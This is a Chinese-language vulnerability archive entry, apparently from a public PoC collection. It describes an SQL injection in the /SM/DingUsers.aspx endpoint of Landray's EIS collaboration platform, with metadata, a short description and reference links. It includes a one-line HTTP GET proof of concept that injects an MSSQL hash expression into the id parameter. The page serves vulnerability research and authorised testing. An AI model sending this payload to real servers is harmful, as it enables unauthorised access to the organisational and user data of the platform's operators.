---
title: 蓝凌EIS智慧协同平台 /SM/DingUsers.aspx SQL 注入漏洞
cve: ''
severity: 高危
type: SQL注入,HW-2025
vendor: landray
product: 蓝凌EIS智慧协同平台
published: '2025-07-18'
poc: Public
language: http
source: https://gobysec.net/updates#
biupoc_url: https://poc.biu.life/ti/KjPgyLeJg8GTxKbveYssFUO9NyfMPeELNcF9pcy9oMWBwC2PpeQAnOL5c8vFWJuMaK7XCLtq3L8XLBwwcJvaIzSQNECclyfSrHy-P3axZ_i31ez-wMAp-khS
references:
- https://cn-sec.com/archives/4323467.html
- https://cn-sec.com/archives/2544293.html
- https://github.com/Co5mos/nuclei-tps/blob/main/http/vulnerabilities/landray/landray-eis-dingusers-sqli.yaml
- https://www.ddpoc.com/DVB-2025-9672.html
- https://blog.csdn.net/WuYSec/article/details/139592616
- https://cn-sec.com/archives/3610199.html
- https://mrxn.net/jswz/landray-eis-fl_define_edit-sqli.html
- https://github.com/Sec-Fork/POC-20250106/blob/main/%E8%93%9D%E5%87%8COA/%E8%93%9D%E5%87%8CEIS%E6%99%BA%E6%85%A7%E5%8D%8F%E5%90%8C%E5%B9%B3%E5%8F%B0UniformEntry.aspx%E5%AD%98%E5%9C%A8SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E(XVE-2024-19181).md
- https://www.ddpoc.com/DVB-2025-8699.html
- https://zhuanlan.zhihu.com/p/1932214870562047555
---

# 蓝凌EIS智慧协同平台 /SM/DingUsers.aspx SQL 注入漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/KjPgyLeJg8GTxKbveYssFUO9NyfMPeELNcF9pcy9oMWBwC2PpeQAnOL5c8vFWJuMaK7XCLtq3L8XLBwwcJvaIzSQNECclyfSrHy-P3axZ_i31ez-wMAp-khS) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **漏洞类型**：SQL注入,HW-2025
- **影响产品**：蓝凌EIS智慧协同平台
- **收录日期**：2025-07-18
- **PoC 状态**：Public

## 描述

蓝凌EIS智慧协同平台的/SM/DingUsers.aspx接口存在SQL注入漏洞。该漏洞由于未对用户提交的参数进行有效过滤和参数化处理，攻击者可构造恶意SQL语句注入到数据库查询中，导致未授权访问敏感数据（如用户信息、组织架构、业务数据等）。此类漏洞通常由于动态SQL拼接不当或未使用安全的数据库访问方式导致，属于高危安全风险。

## PoC

```http
GET /SM/DingUsers.aspx?id=1%20and%201=sys.fn_sqlvarbasetostr(HashBytes('MD5','fisjfqtm'))--+ HTTP/1.1
```

独立文件：[`pocs/2025/2025_蓝凌eis智慧协同平台-sm-dingusers-aspx-sql-注入漏洞.http`](../../pocs/2025/2025_蓝凌eis智慧协同平台-sm-dingusers-aspx-sql-注入漏洞.http)


## 参考链接

- 来源：https://gobysec.net/updates#
- https://cn-sec.com/archives/4323467.html
- https://cn-sec.com/archives/2544293.html
- https://github.com/Co5mos/nuclei-tps/blob/main/http/vulnerabilities/landray/landray-eis-dingusers-sqli.yaml
- https://www.ddpoc.com/DVB-2025-9672.html
- https://blog.csdn.net/WuYSec/article/details/139592616
- https://cn-sec.com/archives/3610199.html
- https://mrxn.net/jswz/landray-eis-fl_define_edit-sqli.html
- https://github.com/Sec-Fork/POC-20250106/blob/main/%E8%93%9D%E5%87%8COA/%E8%93%9D%E5%87%8CEIS%E6%99%BA%E6%85%A7%E5%8D%8F%E5%90%8C%E5%B9%B3%E5%8F%B0UniformEntry.aspx%E5%AD%98%E5%9C%A8SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E(XVE-2024-19181).md
- https://www.ddpoc.com/DVB-2025-8699.html
- https://zhuanlan.zhihu.com/p/1932214870562047555
